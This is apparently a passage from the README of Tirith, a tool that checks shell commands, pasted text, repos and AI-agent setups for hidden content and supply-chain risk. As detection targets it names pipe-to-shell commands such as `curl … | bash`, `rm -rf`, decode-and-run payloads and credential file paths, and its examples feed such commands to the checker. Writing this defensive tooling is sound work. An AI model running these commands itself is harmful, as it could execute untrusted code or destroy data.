- **Invisible Unicode**: zero-width characters (including Mongolian Vowel Separator), bidi controls, soft hyphens, Unicode tags, Hangul fillers, invisible whitespace encoding, math alphanumeric confusables
- **MCP config issues**: insecure HTTP connections, raw IP servers, shell metacharacters in args, duplicate server names, wildcard tool access

### Agent skills

A skill is a folder of instructions and scripts that a coding agent installs and follows. Tirith reads one as data, and never runs it, at three moments: before `npx skills add`, `gh skill install` and similar commands, during `tirith scan`, and before one of its scripts runs.

- **Blocked**: a script that unpacks a long encoded string and runs it, and any site, repository or file on the reviewed list of malicious sources
- **Asked**: a skill that ships its own `node_modules`, tells the agent to run a script on installation, or cannot be read in full. An agent that cannot ask is refused
- **Optional, off by default**: `tirith policy setting block_skill_installs true` refuses every skill install

No finding does not mean that a skill is safe. See [agent skills](docs/troubleshooting.md#agent-skills) for the limits.

### CI / repo supply-chain scanning

`tirith scan` also inspects the files a repo checks in to describe its own build and deploy pipeline. It detects the dangerous *pattern*, not the tool: a SHA-pinned action, a digest-pinned image, a local Terraform module, and a normal `package.json` stay clean.

**What it catches in CI / infrastructure files:**

- **GitHub Actions workflows** (`.github/workflows/*.yml`), an action `uses:` reference pinned to a mutable ref (`@v3`, `@main`) instead of a commit SHA; the `pull_request_target` trigger; a `curl … | bash` pipe-to-shell in a `run:` step; an attacker-controllable `${{ github.event.* }}` value interpolated into a `run:` shell step (script injection)
- **Dockerfiles**: a `FROM` base image on the mutable `latest` tag (or no tag) with no `@sha256:` digest pin
- **Terraform** (`*.tf`), a `module` block sourced from a remote / untrusted location rather than a local path or the Terraform Registry
- **Helm charts** (`Chart.yaml`), a chart dependency from an untrusted chart repository
- **`package.json`**: a `preinstall` / `install` / `postinstall` lifecycle script that runs a dangerous command (pipe-to-shell, obfuscated payload, download-and-run); these hooks run automatically on `npm install`

Three built-in `--profile` values tune the scan: `ci-hardening` (every check at full strength, fail-on `high`), `ai-agent-repo` (keeps injection findings, drops low-value pinning-hygiene noise), and `oss-maintainer` (emphasises contributor-controllable risk when reviewing a change).

```bash
tirith scan ./                          # scan the repo
tirith scan --profile ci-hardening ./   # tune for CI/CD hardening
tirith scan --format sarif ./ > out.sarif
```

### Hidden content detection

Detects content invisible to humans but readable by AI in HTML, Markdown, and PDF:

- **CSS hiding**: `display:none`, `visibility:hidden`, `opacity:0`, `font-size:0`, off-screen positioning
- **Color hiding**: white-on-white text, similar foreground/background (contrast ratio < 1.5:1)
- **HTML/Markdown comments**: prompt injection phrases (High), destructive commands like `rm -rf` or `curl|bash` (Medium), long comments hiding instructions (Low)
- **PDF hidden text**: sub-pixel rendered text (font-size < 1px) invisible to readers but parseable by LLMs

### AI-relevant file hidden-content scanning

`tirith scan` also inspects file types an AI coding agent (or a renderer) reads and acts on, looking for content **smuggled past a human reviewer**. A normal notebook, an ordinary `CLAUDE.md` with visible instructions, and a plain SVG image stay clean, only hidden / smuggled content fires.

- **Jupyter notebooks** (`*.ipynb`), invisible / bidi / zero-width characters in cell source, a base64-encoded blob embedded in source, a cell hidden from the rendered view (`metadata.jupyter.source_hidden` / a `hide_input` tag), and cell *outputs* carrying invisible characters or active / hidden HTML
- **AI agent-instruction files** (`CLAUDE.md`, `AGENTS.md`, `.cursorrules`, and similar), *hidden* directives only: an instruction inside an HTML comment (invisible in rendered Markdown) or a visually-hidden HTML element. These files legitimately contain visible instructions, so ordinary visible instructions never fire
- **SVG images** (`*.svg`), an embedded `<script>`, an inline `on*` event handler, a `javascript:` URI, a remote `xlink:href` / `href`, or an XXE external-entity declaration

### Cloaking detection

`tirith fetch` compares server responses across 6 user-agents (Chrome, ClaudeBot, ChatGPT-User, PerplexityBot, Googlebot, curl) to detect when servers serve different content to AI bots vs browsers.

---

## Operational context & workstation guards

Beyond single commands, several command groups extend the gate to your operating context and workstation state. The ones that touch the hot path are opt-in (a policy flag); the rest run on demand.

**Operational context** (`tirith context`, `ssh`, `iac`, `sudo`). Label your prod cloud / Kubernetes contexts and SSH hosts once, and tirith escalates what matters: a destructive command against a labeled-prod context, an SSH to a labeled-prod host, a Terraform / Pulumi / OpenTofu `apply` with no matching saved plan, or a sudo escalation without a reasoned session window. Labels live in `~/.config/tirith/context-labels.yaml` and `ssh-host-labels.yaml` (or repo-scoped under `.tirith/`).

**Workstation hygiene** (`tirith hygiene`, `persistence`, `aliases`, `env`, `exec`, `path`, `hooks`). Scan for loose-permission credential files and plaintext tokens (`~/.ssh`, `~/.aws`, `~/.kube`, `.npmrc`, `.pypirc`), diff the persistence footholds an attacker uses (shell rc, `authorized_keys`, crontab, LaunchAgents / systemd-user units, git `core.hooksPath`), flag aliases that shadow critical commands or read credentials, audit `$PATH` for hijack ordering, and report a binary's provenance (package owner, code signature, whether it shadows a system command).

**Blast radius & isolation** (`tirith preview`, `watch`, `temp-run`, `taint`, `intend`, `baseline`). Preview the filesystem impact of a destructive command before you run it, diff what a command actually changed afterward, run an untrusted command in a throwaway directory, and track files downloaded from risky sources so executing one later fires a finding. `temp-run` changes only the working directory; it is file isolation, not a sandbox.

## Trust, attestation & incident response

- **Command attestations** (`tirith command-card`) sign a known-good command with an ed25519 key; a trusted card that no longer matches the command fires High.
- **Repo command manifest** (`tirith commands`) is a `.tirith/commands.yaml` allowlist that quiets the unknown-command note for cleared commands and adds an elevation-only `dangerous[]` list (it can tighten a verdict, never weaken one).
- **Honeytokens** (`tirith canary`) plant clearly-synthetic canary tokens; a touch in any checked command, paste, or tool output fires High. Detection is a local store lookup, not a shape match.
- **Secret rotation** (`tirith secret`) reads recent credential findings from your audit log and prints provider-specific rotate / revoke steps for 11 providers. It never rotates anything itself and makes no network calls.
- **Incident mode** (`tirith incident`) declares an "under attack" posture: it forces `fail_mode: closed`, disables the `TIRITH=0` bypass, and elevates the credential-sweep, decode-execute, and suspicious-binary rules until you stop it.

## Output, paste & sharing safety

- **Output-direction defense** (`tirith view`, `tirith output`, `gateway run --filter-output`, and secure-by-default `mcp-server`) neutralizes terminal-deception escapes in command, MCP tool, and resource-read output: OSC 52 clipboard writes, fake prompts, OSC 8 hyperlink mismatch, and title / clear-screen manipulation. It also scans output for prompt injection (raw and deobfuscated) and data-exfiltration beacons. Add custom seeds with `injection_seeds_custom`, and opt in to redacting an injection-only MCP block to a warning (instead of blocking the whole output) with `mcp_redact_injection`. The legacy `mcp-server --unsafe-unsanitized-tool-output` escape hatch is not recommended.
- **Audience-aware redaction** (`tirith share`, `tirith redact`, `tirith logs`) strips secrets and customer / tenant IDs before you paste into a GitHub issue, Slack, an LLM, or a public paste.
- **Paste provenance** (`tirith paste --with-source`, `tirith browser`). With the companion Chrome native-messaging host installed, tirith attributes a pasted command to its source page and flags a paste whose source host differs from where the command runs.

---

## Install

### macOS

**Homebrew:**

```bash
brew install tirith
```

### Linux Packages

**Debian / Ubuntu (.deb):**

Download from [GitHub Releases](https://github.com/sheeki03/tirith/releases/latest), then:

```bash
sudo dpkg -i tirith_*_amd64.deb
```

**Fedora / RHEL / CentOS 8+ and Amazon Linux 2023 (.rpm):**

Download from [GitHub Releases](https://github.com/sheeki03/tirith/releases/latest), then:

```bash
sudo dnf install ./tirith-*.rpm
```

Package installation requires administrator privileges; in an existing root
session, run the commands without `sudo`. Tirith packages neither depend on nor
suggest installing sudo. The optional root-owned approval helper belongs to
`tirith pkg approve`, which currently refuses (contained package execution, its
only consumer, is disabled). The packaged helper is inert: installation creates
no sudoers rule, elevated service, or signing key. Ordinary command checks and
shell protection never need it.
The [installation privileges guide](docs/install-privileges.md) covers all
package formats, manual installs, updates, and removal.

The Linux GNU release binaries target a GLIBC 2.28 ceiling. CI runs both
x86_64 and aarch64 tarballs on AlmaLinux 8, Amazon Linux 2023, and Rocky Linux
9; the `.deb` and x86_64 `.rpm` contain those same canonical binaries.

**Arch Linux (AUR):**

```bash
yay -S tirith
# or: paru -S tirith
```

**Nix:**

```bash
nix profile install nixpkgs#tirith              # from nixpkgs
nix profile install github:sheeki03/tirith      # from upstream flake
# or try without installing: nix run github:sheeki03/tirith -- --version
```

### Android (Termux)

```sh
curl -fsSLO https://raw.githubusercontent.com/sheeki03/tirith/main/scripts/install.sh
TIRITH_ALLOW_UNSIGNED=1 sh install.sh
tirith setup recommended
```

This works in [Termux](https://termux.dev) on 64-bit ARM devices, from Tirith
0.5.5 on. It needs no root and no `sudo`. Termux has no package for
`cosign`, so the installer checks the checksum but not the signature. Update with
`tirith update --allow-unsigned`. There is no npm package for Android.

Tirith has no clipboard check and no containment on Android.
[Android and Termux](docs/android-termux.md) lists what works, how it is tested
and how to build it for other processors.

### Windows

Windows supports detection, scanning, webhooks, policy management, audit
uploads, and `tirith setup`. The PowerShell hook provides PSReadLine preflight
interception, but it does not claim a strict post-accept execution receipt.
Live remote-script execution, daemon mode, and `tirith gateway run` remain
unavailable on Windows.

**Scoop:**

```powershell
scoop bucket add tirith https://github.com/sheeki03/scoop-tirith
scoop install tirith
```

**Chocolatey** (community repository):

```powershell
choco install tirith
# Upgrade an existing Chocolatey installation:
choco upgrade tirith
```

Chocolatey moderation can lag the GitHub release. Run `choco info tirith` to
see the currently approved version. Use Scoop or a signed artifact from
[GitHub Releases](https://github.com/sheeki03/tirith/releases/latest) when the
newest release is required before Chocolatey moderation finishes.

#### Activate PowerShell

Installation and profile setup are separate. If you have a startup block
from **0.5.0 or 0.5.1**, do not load it against a replacement.
PowerShell rejects it with `Cannot convert 'System.Object[]'`, so Tirith was
not active, and it runs `init` without verifying the program. Start with
`-NoProfile` and [review and repair the block](docs/user-journeys.md#refresh-a-managed-powershell-profile).

For the managed hook of 0.5.3 and later, verify the native executable
**before running it**, even for a preview. Use its absolute path, not a
`PATH` lookup or package-manager shim. For Scoop, substitute your own
installation's `apps\tirith\current\tirith.exe`:

```powershell
& 'C:\Users\Alex\scoop\apps\tirith\current\tirith.exe' setup shell --shell pwsh --dry-run
```

Use `pwsh` for PowerShell 7 or `powershell` for Windows PowerShell 5.1.
Keep the quotes; write an apostrophe inside the path as `''`. Check that the
preview names the intended console profile, then repeat without `--dry-run`.
Open a fresh interactive console with PSReadLine and run the same absolute
executable with `doctor`. This checks configuration, not native blocking.

Managed setup saves the bundled hook in the profile. At startup, the selected
path must still resolve to the approved physical executable. The profile
checks the SHA-256 of both the executable and the saved hook, then loads
those exact hook bytes with the physical checker path. It does not launch
`init` or evaluate child output. `init --shell pwsh` is a separate manual
option, not a second startup line. See [PowerShell setup, conflicts and
upgrades](docs/user-journeys.md#protect-a-powershell-console).

### Cross-Platform

**npm:**

```bash
npm install -g tirith
```

**Cargo:**

```bash
cargo install tirith
```

**[Mise](https://mise.jdx.dev/)** (official registry):

```bash
mise use -g tirith
```

**asdf:**

```bash
asdf plugin add tirith https://github.com/sheeki03/asdf-tirith.git
asdf install tirith latest
asdf global tirith latest
```

**Docker:**

```bash
docker run --rm ghcr.io/sheeki03/tirith check -- "curl https://example.com | bash"
```

### Activate

For zsh, bash and fish, let Tirith edit the startup file. The first command only
shows the changes, the second one makes them:

```bash
tirith setup recommended --dry-run
tirith setup recommended
```

Then open a new terminal and run `tirith status`. Setup uses the shell you are
in; add `--shell zsh`, `bash` or `fish` for another one. It also saves the
Balanced profile; `--profile comfortable` or `--profile strict` picks another
one. A Tirith line that you added by hand is kept. To undo the setup, run
`tirith policy operation OPERATION_ID --action undo` with the ID that it printed.

For [PowerShell](#activate-powershell), use managed setup. For Nushell, which can
only warn, run `tirith setup shell --shell nushell`.

The manual alternative is one line in `.zshrc`, `.bashrc` or `config.fish`. Check
first that `tirith` resolves to your trusted binary:

```bash
eval "$(tirith init --shell zsh)"   # in ~/.zshrc
eval "$(tirith init --shell bash)"  # in ~/.bashrc
tirith init --shell fish | source   # in ~/.config/fish/config.fish
```

| Shell | Hook type | Tested on |
|-------|-----------|-----------|
| zsh | accept-line + paste widgets | 5.8+ |
| bash | enter-key macro or preexec (two modes) | 3.2 compatibility path; 5.0+ for the fully tested modern path |
| fish | Enter-key + `fish_clipboard_paste` handlers | 3.5+ |
| PowerShell | PSReadLine Enter and Ctrl+V preflight | PowerShell 7 (`--shell pwsh`) on macOS. Windows PowerShell 5.1 (`--shell powershell`) is a compatibility target. [Native Windows editing](docs/shell-hook-conformance.md#powershell-activation-and-editing) is unqualified for both editions. |

Bash uses enter mode when a capability self-test has proven it works for your bash, and preexec otherwise. Since 0.4.1 that self-test passes on stock GNU bash, so enter mode is the ordinary outcome once `tirith setup` or `tirith doctor` has run it; the shell hook reads the cached verdict at startup. See [troubleshooting](docs/troubleshooting.md#bash-enter-mode-vs-preexec-mode) for details on the modes, the self-test, and SSH fallback behavior.

macOS's system Bash 3.2 remains a compatibility path, not the modern blocking
baseline. Its DEBUG-trap behavior can prevent the trampoline from sticking;
Tirith announces the resulting degradation when its heartbeat can observe it,
which may be one command later. Use Bash 5+ or a proven enter-mode path when a
strict Bash authorization gate is required.

> [!WARNING]
> Bash's preexec mode is warn-only by default. Set `TIRITH_BASH_PREEXEC_ENFORCE=1` for conditional blocking. Tirith scans the trustworthy typed line once, enables its own `extdebug` only after a block verdict, and releases it before `PROMPT_COMMAND` runs. If prompt boundaries or a caller-owned DEBUG trap cannot be preserved safely, or `extdebug` is already user-enabled, Tirith visibly leaves preexec interception off instead of clobbering shell state.

#### Enforcement by shell

| Shell | Behavior |
|---|---|
| bash **enter mode** | **Reliable blocking.** Binds Enter to a readline macro that runs the checker and then a guarded accept-line, so a command can be stopped before bash commits to running it. Selected wherever the capability self-test (`tirith doctor --simulate-enter`) has proven delivery and blocking for the running bash, which since 0.4.1 it does on stock GNU bash. A persisted safe-mode flag, an SSH session, or a forced `TIRITH_BASH_MODE=preexec` still selects preexec. |
| bash **preexec + `TIRITH_BASH_PREEXEC_ENFORCE=1`** | **Conditional blocking.** Scans one trustworthy whole line, then turns on Tirith-owned `extdebug` only for a block and restores it at the next prompt. Existing string/array `PROMPT_COMMAND` entries keep their order and run outside scanning. Enforcement visibly refuses or downgrades when history is filtered or an alias / command substitution / `eval` makes the typed line drift from `BASH_COMMAND`; unsafe prompt/DEBUG ownership or user-owned `extdebug` leaves interception explicitly off rather than mutating user state. |
| bash **preexec** (no enforce flag) | Warn-only. Prints a DETECTED banner on risky commands; does not block. The fallback when the enter-mode self-test has not proven delivery works, or when enter mode is otherwise unavailable. |
| zsh, fish | Reliable blocking in their Enter/accept-line handlers, before the native shell handoff. Notification-only preexec events are not treated as authorization gates. |
| PowerShell | PSReadLine preflight only, with no strict execution receipt. An unexpected checker exit can allow Enter with a visible warning. [Console coverage](docs/shell-hook-conformance.md#powershell-activation-and-editing) is host-specific. |
| nushell | Warn-only (does not currently support command interception). |

For line-level blocking on bash, run `tirith doctor --simulate-enter`; if delivery works, enter mode is enabled. Where it does not, use preexec enforce for "blocks when possible; tells you honestly when it can't."

Interactive bash, zsh, and fish use a protocol-v3 execution receipt after the
preflight decision. At hook load, they resolve and pin one absolute Tirith
executable and register a one-time capability bound to the live shell process,
shell family, session, user, and executable identity. A receipt then moves
through `Prepared`, `Armed`, `Consuming`, and a terminal
`Committed`/`Conflict`/`Discarded` state. This improves attribution and replay
resistance, but shell evidence is deliberately recorded as unresolved rather
than proof that every command component executed. Tirith itself owns any
approval or warning-acknowledgement prompt before returning an armed receipt;
the hook cannot attach those facts later. Zsh and fish consume the armed
receipt synchronously in the same line-acceptance handler and hand the command
to the native shell only after that transition succeeds. If consumption fails
in a blocking mode, the hook withholds the command even if reconciliation
recovers a committed receipt. Submit the command again for a fresh check.
PowerShell has preflight blocking without this strict receipt protocol.

A nested shell receives its own process-bound capability even when it inherits
the session ID. Re-sourcing the hook in the same process never mints another
bearer. If `exec` replaces a live shell without changing its PID/start identity,
the replacement cannot recover the deliberately non-exported bearer and runs in
visibly degraded legacy mode; start a fresh terminal or child shell to restore
strict receipts. `exec "$SHELL"` is not a receipt-protocol restart because it
preserves that process identity.

**Nix / Home-Manager:** tirith must be in your `$PATH` when the hook is sourced.
Bash, zsh, and fish then pin that resolved executable for the shell session;
restart the shell after replacing or upgrading the binary. Adding it to
`initContent` alone is not enough.

```nix
home.packages = [ pkgs.tirith ];

programs.zsh.initContent = ''
  eval "$(tirith init --shell zsh)"
'';
```

### Updating and verifying tirith

Run these commands only from a trusted installation. If a binary changed
unexpectedly, verify it against a trusted package **without running it**;
`verify-self` would already be executing that binary. Verification and updates
reach the network only when you run them.

```bash
tirith verify-self          # is this binary the genuine, unmodified release?
tirith update               # update to the latest release
tirith version --provenance # version, build info, install method, verification
```

**`tirith verify-self`** confirms the running binary is the genuine, unmodified binary from an official release. It re-downloads the release archive for your version and target, verifies it against the signed release `checksums.txt`, verifies the cosign signature over `checksums.txt` when [`cosign`](https://github.com/sigstore/cosign) is installed, and confirms the running binary is byte-identical to the official one. If full verification is not possible, a local dev build, no network, an install tirith cannot identify, it says so honestly rather than reporting a false "verified". With `cosign` absent the checksum is still verified (reported as `verified-checksum-only`); install `cosign` for full signature verification (`verified-signed`).

**`tirith update`** is package-manager-aware:

- **Package-manager installs** (Homebrew, cargo, npm, Scoop, AUR, apt/dnf) are never self-modified. tirith prints the exact command to run instead, e.g. `brew upgrade tirith`. Updating through the package manager keeps its database consistent.
- **Self-replaceable installs** (the `install.sh` tarball, a standalone binary, or a securely owned Tirith release cached under a Hermes root (`HERMES_HOME`, or `~/.hermes` when that variable is unset; Unix only)) are updated in place: tirith downloads the latest release, verifies it, then atomically swaps the binary, keeping the previous one as a `tirith.tirith-previous` sidecar. The cosign signature is verified by **default**: if it cannot be verified (cosign missing, or the release published no signature) the update aborts. Pass `--allow-unsigned` to fall back to checksum-only verification; a checksum mismatch always aborts regardless. `tirith update --rollback` reverts to the previous binary; `--dry-run` shows what would happen without changing anything. Updates remain explicit: Tirith never checks for or installs a new binary in the background.

**PowerShell:** reopening alone does not approve a new executable. After an
upgrade, downgrade or move, [review the image and refresh the managed
profile](docs/user-journeys.md#upgrade) before starting a new hooked session.

**After an upgrade, refresh agent integrations.** Installed agent adapters are files that `tirith setup` wrote, and upgrading the binary does not rewrite them. Run `tirith doctor`: it marks outdated adapters STALE, marks those that the agent's own settings do not start NOT STARTED, and prints the command for each. Then run `tirith setup <host> --scope <scope> --force` for each one (from inside the project for a project-scope setup) and restart the host. Adapters installed by 0.4.x do not enforce the 0.5.0 approval requirement until they are refreshed; see the [0.5.0 release notes](docs/release-notes-0.5.0.md).

> [!NOTE]
> The install scripts (`scripts/install.sh` and the Windows `install.ps1`) also verify the release's cosign signature by **default** and abort if [`cosign`](https://github.com/sigstore/cosign) is missing or the signature cannot be verified. Install `cosign` first, or set `TIRITH_ALLOW_UNSIGNED=1` to install with checksum-only verification (not recommended). A checksum or signature mismatch always aborts regardless of this opt-out.

### Shell Integrations

**Oh-My-Zsh:**

```bash
git clone https://github.com/sheeki03/ohmyzsh-tirith \
  ${ZSH_CUSTOM:-~/.oh-my-zsh/custom}/plugins/tirith

# Add tirith to plugins in ~/.zshrc:
plugins=(... tirith)
```

### AI Agent Integrations

Use `tirith setup <tool>` for one-command configuration. This is the complete
named setup surface, including both the earlier integrations and the additions
released in 0.4.0:

| Host | Setup | Protection layer installed by setup | Scope |
|---|---|---|---|
| Claude Code | `tirith setup claude-code --with-mcp` | Blocking `PreToolUse`; MCP optional | Project default or user |
| Cline | `tirith setup cline` | Blocking `PreToolUse` on POSIX and PowerShell, plus MCP; host runs the tool if the hook process fails | User only; hooks must be enabled in Cline |
| OpenAI Codex | `tirith setup codex` | MCP gateway; optional non-interactive zsh guard with `--install-zshenv` | User only |
| GitHub Copilot CLI | `tirith setup copilot-cli --scope user` | Blocking `preToolUse` hook | Project default or user; Copilot skips a project hook until you trust the folder |
| Continue | `tirith setup continue` | MCP only | Project only |
| Cursor | `tirith setup cursor` | `beforeShellExecution` hook plus MCP gateway; optional zsh guard | Project default or user |
| Vercel Labs fx | `tirith setup fx` | MCP only | Trusted user profile only |
| Gemini CLI | `tirith setup gemini-cli --with-mcp` | Blocking `BeforeTool`; MCP optional | Project default or user |
| Grok Build | `tirith setup grok-build` | POSIX `PreToolUse` plus MCP; host can fail open on hook error/timeout | Project default or user |
| Kiro CLI | `tirith setup kiro` | Blocking `preToolUse` hook | Project default or user; Kiro CLI 2 also needs the Tirith-enabled agent |
| OMP / Oh My Pi | `tirith setup omp` | Blocking `tool_call` guard plus MCP | User/profile only |
| OpenClaw | `tirith setup openclaw` | Blocking `before_tool_call` plugin | Project default or user |
| OpenCode | `tirith setup opencode` | MCP only | Project default or user |
| OpenHands CLI | `tirith setup openhands` | POSIX `pre_tool_use` hook plus user MCP; host can fail open on hook error | User default; project hook also supported |
| Pi CLI | `tirith setup pi-cli` | Blocking `tool_call` extension | Project default or user |
| Prime Agent | `tirith setup prime-agent` | Blocking bash/IPython guard plus MCP | User only |
| Roo Code | `tirith setup roo-code` | MCP only | Project only |
| VS Code | `tirith setup vscode` | Workspace `PreToolUse` hook, not yet [confirmed in a live editor](mcp/clients/vscode.md#check-that-vs-code-loads-the-hook), plus MCP gateway; optional zsh guard | Project only |
| Windsurf | `tirith setup windsurf` | `pre_run_command` hook plus MCP gateway; optional zsh guard | User only |

An MCP-only row exposes Tirith's tools but does not force the host to call them.
A hook row is automatic only after the host has loaded the generated artifact
and still honors its refusal contract. Run `tirith doctor`, restart the host,
and perform the host-shaped allow/block check after setup and every upgrade.
After an upgrade, first re-run `tirith setup <host> --scope <scope> --force` for
every adapter that `tirith doctor` marks STALE or NOT STARTED.
Full config paths, precedence rules, fail-open behavior, and verification steps
are in the
[agent integration and trust matrix](mcp/clients/mcp-only-agents.md).
See `mcp/clients/` for the host-specific guides that are available.

### CI/CD Integration

**GitHub Action** with SARIF upload to GitHub Security tab:

```yaml
- uses: sheeki03/tirith@v0.5.5
  with:
    version: 0.5.5
    fail_on: high
    sarif: true
```

The action's pinned dependencies use the Node 24 action runtime. Self-hosted
runners must use [Actions Runner v2.327.1 or newer](https://github.com/actions/runner/releases/tag/v2.327.1);
GitHub-hosted runners already satisfy this requirement.

Also available as a **pre-commit hook**: see `.pre-commit-hooks.yaml` in this repo.

Scan supports `--include`, `--exclude`, `--profile` (loads named profiles from policy), and `--ignore` filters for targeted CI scanning.

### Rule Documentation

```bash
tirith explain --rule pipe_to_interpreter   # severity, examples, remediation, MITRE ATT&CK
tirith explain --rule curl_pipe_shell --fix # just the remediation ("what to do instead")
tirith explain --list --category terminal   # all rules in a category
```

### Remediation, "what to run instead"

Every finding carries a per-rule remediation: a short, accurate "how to make
this safe" line, shown under each finding (`Fix:`) and in `--format json`.
`tirith explain --rule <id> --fix` prints that remediation on its own.

When a command is blocked or warned, `tirith check --suggest` additionally
prints remediation for the *actual* command. It includes a concrete executable
rewrite only for a narrow mechanical transform whose final command is verified
under the same effective policy:

```bash
tirith check --suggest -- 'curl -fsSL https://example-cli.dev/i.sh | bash'
# → try: '/usr/local/bin/tirith' run --capsule --script-stdin --interpreter bash \
#          'https://example-cli.dev/i.sh'
```

On x86_64 Linux, when Tirith is installed at a fixed root-managed system path
and the command's URL, shell, arguments, and stdin behavior can be decoded
exactly, the rewrite routes pipe-to-shell through Tirith's bounded, reviewed,
hash-verified, fail-closed capsule runner. The absolute Tirith path prevents a
later `PATH` shadow from changing what runs. At execution, the runner also
requires the selected interpreter's first `PATH` hit to be root-managed, binds
its bytes before downloading, and preserves that shell instead of trusting the
remote shebang. Other architectures, platforms, and user-owned Tirith
installations keep this remediation as guidance. For curl, executable rewrites
additionally require both
fail-on-HTTP-error and redirect-following semantics (`-f` and `-L`, including a
bundle such as `-fsSL`). Dynamic or malformed URL tokens, unsupported
interpreter arguments, PowerShell, Cmd, and ambiguous pipelines remain
guidance-only. Executable suggestions are limited to the verified, fail-closed
pipe runner. Archive, dotfile, TLS-flag removal, HTTP-to-HTTPS changes, sudo
narrowing, environment scrubbing, and package-name corrections
are guidance-only because their exact shell, network, privilege, environment,
or registry semantics are not mechanically provable. For any finding without a
safe mechanical rewrite, Tirith says so plainly and shows the remediation
instead; it never emits a guessed command. The flag is advisory: it changes
neither the verdict nor the exit code.

### Daemon Mode (Unix)

Optional background process for sub-millisecond latency and network-aware enrichment (shortened URL resolution, DNS blocklist checks):

```bash
tirith daemon start       # tirith check auto-delegates when running
tirith daemon stop        # stop and start it again after an update
```

> [!NOTE]
> Daemon mode is Unix-only today.

---

## Profiles, dashboard and team policy

Personal changes are previewed first and saved as operations you can inspect,
apply, cancel or undo (`tirith policy operation ID`). They edit only the lines
they own in your policy file and keep its comments and layout.

- **Protection profiles:** `tirith policy profile balanced --dry-run` previews
  Comfortable, Balanced (the default) or Strict; `tirith policy setting` changes
  one field. `tirith policy rollout prepare` measures a profile against your own
  commands before you activate it. See
  [profiles and settings](docs/profiles-and-settings.md).
- **Is this terminal protected?** `tirith status` and `tirith doctor` report
  whether the loaded Bash, Zsh or Fish hook is current, stale (for example from
  before an upgrade) or not loaded. `tirith doctor --verify-shell` observes
  blocking in the calling shell; see
  [caller-shell verification](docs/caller-shell-verification.md).
- **Local dashboard:** `tirith dashboard` opens a loopback-only page with a
  single-use sign-in code for settings, history, project review, trust grants,
  team policy, saved changes, support reports, audit retention and a
  "Refresh threat DB now" button. Binary updates stay in the terminal. See
  [dashboard](docs/dashboard.md).
- **Team policy (optional, self-hosted):** run `tirith-policy-server`, publish a
  reviewed policy, and enroll each device explicitly. Enrolled devices refresh
  the policy in the background; when offline they keep enforcing the last good
  team policy, with a warning, for a grace period (72 hours by default) before
  failing closed. See [team policy](docs/team-policy.md).
- **Review before you trust:** `tirith review` statically reviews a project's
  dependency, hook, AI-instruction and MCP files, and `tirith pkg inspect` /
  `tirith pkg diff` inspect npm tarballs without extracting or running them. See
  [project review](docs/project-review.md) and
  [npm inspection](docs/npm-inspection.md).

[Everyday workflows](docs/user-journeys.md) walks through setup, interruptions,
upgrade and removal.

## Commands

The everyday commands:

| Command | What it does |
|---------|-------------|
| `tirith check -- <cmd>` | Analyze a command without executing it (`--suggest` adds remediation and, when verified, a narrow mechanical rewrite) |
| `tirith paste` | Check pasted content (called automatically by shell hooks) |
| `tirith scan [path]` | Scan files, directories, and configs (`--profile`, `--format sarif`, `--ci`) |
| `tirith run [--capsule] <url>` | Inspect a remote script (`--no-exec` on Unix); Linux live execution is contained and fail-closed by default, using the exact reviewed bytes from a sealed anonymous descriptor (`--capsule` is a legacy compatibility spelling) |
| `tirith fix -- <cmd>` | Interactively apply a verified fail-closed pipe-runner rewrite when available; otherwise show guidance |
| `tirith score <url>` / `diff <url>` | Break down a URL's trust signals, or show where suspicious characters hide |
| `tirith explain --rule <id>` / `why` | Rule docs and remediation, or explain the last trigger |
| `tirith status` / `doctor` | Are you protected? Loaded-hook freshness, install, hooks, and policy (`--verify-shell`, `--fix`, `--quick`) |
| `tirith setup <tool>` / `init` | Reviewed shell/profile setup (`setup recommended`), one-command AI-tool setup, or print the shell hook |
| `tirith policy {init,validate,test}` | Scaffold, validate, and dry-run your policy |
| `tirith policy {profile,setting,operation,rollout}` | Preview and apply personal profiles and settings; inspect, apply, cancel or undo saved operations |
| `tirith policy team` | Connect to and enroll in an optional self-hosted team policy |
| `tirith trust {add,list,explain,revoke,remove}` | Manage trust grants (narrow scope, 30-day TTL by default) |
| `tirith dashboard` | Local loopback dashboard for settings, history, review, trust and team policy |
| `tirith review` | Read-only review of a project's dependency, hook, AI and MCP files |
| `tirith threat-db update` | Download and verify the signed threat database |
| `tirith package risk <eco> <name>` | Score a package's supply-chain risk |
| `tirith ecosystem scan [path]` | Score every declared dependency in a project |
| `tirith package inspect --artifact <wheel>` | Inspect exact Python artifact bytes, startup hooks, native code, RECORD integrity, and cross-wheel execution chains |
| `tirith pkg approve` | Currently disabled: after its native-authority check it refuses with `private_input_execution_unqualified` and records no approval |
| `tirith pkg install` | Currently disabled on every host: refuses with `private_input_execution_unqualified` before resolver or package execution |
| `tirith pkg verify-env` | Verify an existing Python environment without installing packages |
| `tirith mcp {lock,verify}` | Pin and gate a repo's MCP servers |
| `tirith gateway run` | Proxy an upstream MCP server and enforce configured request/output boundaries (Unix) |
| `tirith daemon start` | Background daemon for faster checks (Unix) |

Explicit, opt-in surfaces. None of these run implicitly, and none has a daemon or a background monitor:

| Command | What it does |
|---------|-------------|
| `tirith task check` | Preview. Assess an untrusted task envelope (issue body, PDF, web page) and report which effects it would be allowed. Executes nothing and stops nothing |
| `tirith capsule run --preset untrusted-project` | Copy an untrusted project into a held ephemeral directory and run an exact argv in a fail-closed capsule. Enforceable on native x86_64 and AArch64 Linux with usable Landlock and seccomp; hosts missing required controls refuse before anything is copied or spawned |
| `tirith browser audit` | Read-only integrity audit of installed Chromium-family extension source trees, with drift against a signed baseline |
| `tirith pkg attest-npm` | Ask the project's own npm to verify its installed packages' registry signatures, bound to the exact lockfile and install tree |
| `tirith attest {build,verify-build,deployment,verify-deployment}` | Point-in-time receipts over two trees and over deployed routes. Not a reproducible-build claim, and not continuous monitoring |

That is the daily-driver set. tirith groups its commands into 8 categories: scan & analyze, status & health, setup, policy & trust, shell & system guards (`hygiene`, `persistence`, `exec`, `path`, `context`, `ssh`, `sudo`, `iac`), supply-chain, AI-agent integrations, and forensics & response. Run `tirith --help` for the categorized list, or see the **[full command reference](docs/commands.md)**. The global `--quiet` flag (or `TIRITH_QUIET=1`) silences advisory output without hiding errors, verdicts, or security notices.

---

## Design principles

- **Offline is a hard boundary**: `paste`, `score`, `diff`, and `why` make zero
  network calls. `tirith check` can query configured OSV/deps.dev/ecosyste.ms,
  CISA KEV, and Safe Browsing sources and can trigger the periodic threat-DB
  refresh below. `tirith check --offline` (or `TIRITH_OFFLINE=1`) suppresses all
  of those HTTP and DNS paths, reads only existing runtime caches, and reports
  cache misses as incomplete verification rather than a clean result.
